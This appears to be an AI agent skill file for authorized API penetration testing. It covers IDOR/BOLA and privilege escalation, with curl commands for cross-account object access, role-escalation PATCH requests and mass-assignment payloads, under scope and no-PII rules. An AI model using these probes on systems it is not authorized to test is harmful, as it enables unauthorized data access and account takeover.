---
name: idor-access
description: Methodical IDOR/BOLA exploitation - enumerate object IDs, test horizontal vs vertical access, mass assignment, privilege escalation patterns on APIs.
---

# IDOR / BOLA & Access Control

Find and exploit **Insecure Direct Object References / Broken Object Level Authorization** methodically — not by guessing IDs randomly, but by understanding the ID space and role model.

---

## Scope & Authorization reminder

| Rule | Detail |
|---|---|
| Authorized targets only | Only in-scope API endpoints. Do not enumerate other tenants/customers you are not authorized to see. |
| Minimal read | Access 1–3 sample objects to prove the flaw. Never dump an entire table of other users' data. |
| No destructive writes | Do NOT delete, modify, or transfer other users' objects unless explicitly authorized. Use read-only requests. |
| No real PII | Mask any personal data found in evidence; report the vulnerability class, not the data itself. |
| Test accounts | Prefer multiple low-privilege accounts (provided by the user). Do not use real production users as targets. |
| Log everything | Record endpoint, method, ID tested, expected vs actual result. |

---

## Roadmap

```
Phase 0 Build account & endpoint inventory
  → Phase 1 Map the object ID space
  → Phase 2 Horizontal access test (IDOR)
  → Phase 3 Vertical access test (BOLA / privilege escalation)
  → Phase 4 Mass assignment
  → Phase 5 Verify + evidence
```

---

## Phase 0 — Build account & endpoint inventory

You need **at least two test accounts** (A and B) to demonstrate IDOR — a single account cannot prove cross-object access.

```bash
# If the user provided test credentials, register/login and capture tokens
# Otherwise, use one public-facing endpoint + one authenticated endpoint pair as a proxy test

# Save both accounts' auth cookies/tokens
echo "A: <cookie or bearer token>" > /tmp/idor_a.env
echo "B: <cookie or bearer token>" > /tmp/idor_b.env
```

List endpoints that return object data (from api-recon artifacts):

```bash
grep -E "(GET|POST|PUT|DELETE)" /tmp/recon/api_merged.txt | head -30
```

---

## Phase 1 — Map the object ID space

Understand the ID structure before guessing:

| ID type | How to map |
|---|---|
| Sequential integer | Easy; enumerate `1, 2, 3...` around your own ID |
| UUID | Cannot brute-force; try **leakage** — search for UUIDs in the response of a related endpoint (e.g. `user_id` inside a public object), in error messages, or in logs |
| Hashed ID | Check if reversible; test short prefixes; look for a predictable pattern |
| Slug / email / username | Try a second account's known identifier |

```bash
# Find your own ID
curl -s -H "Authorization: Bearer $A_TOKEN" "http://target/api/user/me" | head -20
# Search responses for other user IDs / object IDs
curl -s -H "Authorization: Bearer $A_TOKEN" "http://target/api/projects" | grep -oE '"(id|user_id|owner)":[^,]+' | head -10
# Search for numeric gaps
curl -s -H "Authorization: Bearer $A_TOKEN" "http://target/api/projects" | grep -oE '"id": ?[0-9]+' | sort -n | head -20
```

---

## Phase 2 — Horizontal access test (IDOR)

For each object-returning endpoint, try accessing B's object with A's token:

```bash
# Get an object ID owned by B
B_ID=$(curl -s -H "Authorization: Bearer $B_TOKEN" "http://target/api/profile" | jq -r '.id')

# Try to access B's object with A's token — IDOR if it works
curl -s -i -H "Authorization: Bearer $A_TOKEN" "http://target/api/profile/$B_ID" | head -20

# Try write operations ONLY if the endpoint supports safe probes (e.g. change B's object title to itself, no change)
curl -s -X PATCH -H "Authorization: Bearer $A_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"title": "same-title-unchanged"}' "http://target/api/profile/$B_ID" | head -10
```

Variants to try:

| Variant | How |
|---|---|
| Method confusion | `GET` object via `POST /api/object?_method=GET` or `X-HTTP-Method-Override: GET` |
| Alternate ID field | Swap `id` for `uuid`, `slug`, or `user_id` if multiple exist |
| Batch endpoints | `POST /api/objects/batch` with B's IDs in body; often bypasses per-object checks |
| Embedded objects | Object A may embed a link to B's object; test if that link is enforced on read |
| Case / type confusion | `"id": "1"` vs `"id": 1`; `"id": "01"` vs `"id": "1"`; null values |

---

## Phase 3 — Vertical access test (BOLA / privilege escalation)

Try to access objects that belong to a higher-privilege role:

```bash
# Try A to read an admin-only endpoint
curl -s -i -H "Authorization: Bearer $A_TOKEN" "http://target/api/admin/users" | head -20

# Try to modify role in profile
curl -s -X PATCH -H "Authorization: Bearer $A_TOKEN" -H "Content-Type: application/json" \
  -d '{"role": "admin"}' "http://target/api/user/me" | head -10

# Try to escalate via an ID-based action
curl -s -X POST -H "Authorization: Bearer $A_TOKEN" -H "Content-Type: application/json" \
  -d '{"user_id": "'$B_ID'", "action": "grant_admin"}' "http://target/api/admin/actions" | head -10
```

Escalation patterns to test:

| Pattern | Example |
|---|---|
| Role in token, trusted blindly | Forge JWT with `role: admin` (see auth-attacks skill) |
| Missing permission check on one route | `GET /api/user/:id/secret` works for A on B's ID |
| Object-level check missing on UPDATE/DELETE | A can change B's email even though A can't read B's email |
| Hidden endpoints | `/api/v1/user/...` vs `/api/v2/user/...` — old versions sometimes lack checks |
| Verbs | `POST` required? Try `PATCH`, `PUT`, `DELETE` on the same path |

---

## Phase 4 — Mass assignment

Send extra fields that should be server-controlled:

```bash
# Registration / profile update — try adding admin/role flags
curl -s -X POST -H "Content-Type: application/json" \
  -d '{"username":"newuser","password":"pw12345","role":"admin","is_admin":true,"is_staff":true,"verified":true,"email_verified":true}' \
  "http://target/api/register" | head -15

# Profile PATCH — try adding an ID field to hijack another object
curl -s -X PATCH -H "Authorization: Bearer $A_TOKEN" -H "Content-Type: application/json" \
  -d '{"id": "'$B_ID'", "name": "attacker-name"}' "http://target/api/profile" | head -10
```

Confirm by re-reading the profile: did the extra field persist? Did role change? Report only the field you actually managed to write.

---

## Phase 5 — Verify & evidence

| Finding | Minimum evidence |
|---|---|
| IDOR (read) | Two accounts A and B; A's request to B's object returning B's data; mask actual PII |
| IDOR (write) | A's request changing B's object (change a benign field like "notes" to itself, or use a test account) + after-state screenshot |
| BOLA (vertical) | Low-priv token accessing an admin-only endpoint successfully |
| Mass assignment | Request with extra field + response showing it persisted; never prove via actual admin takeover of a real user |
| API version bypass | Same request on two API versions showing different authorization results |

For each, save the exact request (method, URL, headers, body) and response (status, body snippet) — masked.

---

## Common failures

| Failure | Fix / alternative |
|---|---|
| 403 on B's object ID | Try different HTTP methods (PATCH/DELETE may lack the check even if GET has one), or try the object ID embedded in a parent object |
| Sequential ID enumeration returns 404 for all | Check for an offset/pagination or filter parameter; IDs may start from a different base (e.g. 10000) |
| UUID-based IDOR — can't guess | Look for UUID leakage in API responses, error messages, logs, or public endpoints that embed another user's UUID |
| Rate-limited on enumeration | Slow to 1/s; use `--delay` in ffuf; batch by only testing a few IDs |
| No test accounts available | Ask the user for at least 2 accounts; without them, IDOR cannot be conclusively proven — report as "needs testing with two accounts" |
| Mass assignment ignored | Check field naming conventions (`snake_case` vs `camelCase`, `isAdmin` vs `admin_role`); try GraphQL mutation input objects |
| 200 response but no actual access | The server may return the object but with empty/dummy fields; verify the data actually belongs to B by checking a unique field |
| Stuck ≥ 3 attempts | Stop and switch to a different endpoint class; IDOR is endpoint-specific, not global |

---

## Definition of done

- [ ] At least two accounts used; IDOR conclusively proven (or rules explain why not).
- [ ] Object ID space mapped (sequential / UUID / hashed) with evidence.
- [ ] Both horizontal and vertical access tested.
- [ ] No destructive writes, no bulk data dumps, no real PII exposed in the report.
- [ ] Evidence for every finding saved with masked data.
